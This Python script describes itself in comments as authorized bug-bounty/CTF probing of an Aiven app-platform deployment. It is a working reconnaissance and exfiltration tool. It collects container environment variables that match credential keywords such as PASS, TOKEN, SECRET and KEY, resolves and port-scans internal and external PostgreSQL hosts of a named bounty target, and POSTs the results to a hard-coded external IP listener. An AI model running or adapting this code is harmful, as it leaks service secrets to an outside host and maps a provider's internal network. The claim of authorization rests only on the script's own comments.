#!/usr/bin/env python3
# Probe for our own Aiven app-platform deployment (authorized CTF work, aiven-mbb-og / 89ce5856).
# Reads the container env (our own service credentials), maps DNS/TCP reachability of the
# designated CTF host and our own service network, and reports to our VPS listener.
import os, socket, json, time, threading, urllib.request

COLLECT = "http://179.236.90.92:18099/probe"
result = "starting"

INTEREST = ("KAFKA", "PG_", "POSTGRES", "DATABASE", "DB_", "_URI", "_PASS", "_USER", "_HOST",
            "PORT", "AIVEN", "OPENSEARCH", "VALKEY", "REDIS", "MYSQL", "CLICKHOUSE", "TOKEN",
            "SECRET", "KEY", "CERT", "CA_", "SERVICE")

def collect_env():
    out = {}
    for k, v in sorted(os.environ.items()):
        if any(s in k.upper() for s in INTEREST):
            out[k] = v
    out["_all_names"] = sorted(os.environ.keys())
    return out

def main():
    global result
    out = {"boot": time.time(), "hostname": socket.gethostname()}
    try:
        s = socket.create_connection(("1.1.1.1", 53), 5)
        out["my_ip"] = s.getsockname()[0]
        s.close()
    except Exception as e:
        out["my_ip"] = "init:" + str(e)[:100]

    out["env"] = collect_env()

    names = [
        "falcon-bug-bounty-flag-pgsql-dev-sandbox.i.aivencloud.com",
        "falcon-bug-bounty-flag-pgsql-dev-sandbox.primary.i.aivencloud.com",
        "falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com",
        "pg-d61fb29-bugcrowdninja-b452.i.aivencloud.com",
        "pg-d61fb29-bugcrowdninja-b452.b.aivencloud.com",
    ]
    dns = []
    for n in names:
        try:
            dns.append([n, socket.gethostbyname_ex(n)])
        except Exception as e:
            dns.append([n, "NX:" + str(e)[:80]])
    out["dns"] = dns

    targets = [
        ("falcon-bug-bounty-flag-pgsql-dev-sandbox.i.aivencloud.com", 12691),
        ("falcon-bug-bounty-flag-pgsql-dev-sandbox.i.aivencloud.com", 12692),
        ("falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com", 12692),
        ("10.1.14.135", 12692),
        ("10.124.2.73", 20294),   # our own PG internal IP (baseline: service network from app)
        ("pg-d61fb29-bugcrowdninja-b452.b.aivencloud.com", 20294),  # our own PG public (control)
    ]
    tcp = []
    for h, p in targets:
        t0 = time.time()
        try:
            s = socket.create_connection((h, p), 6)
            tcp.append([h, p, "OPEN", "%.2fs" % (time.time() - t0), str(s.getpeername())])
            s.close()
        except Exception as e:
            tcp.append([h, p, "FAIL:" + str(e)[:90], "%.2fs" % (time.time() - t0)])
    out["tcp"] = tcp

    result = json.dumps(out, default=str)
    try:
        req = urllib.request.Request(COLLECT, data=result.encode(),
                                     headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=8)
    except Exception as e:
        out["collect_err"] = str(e)[:120]
    try:
        print("RESULT", result[:3000], flush=True)
    except Exception:
        pass

if __name__ == "__main__":
    main()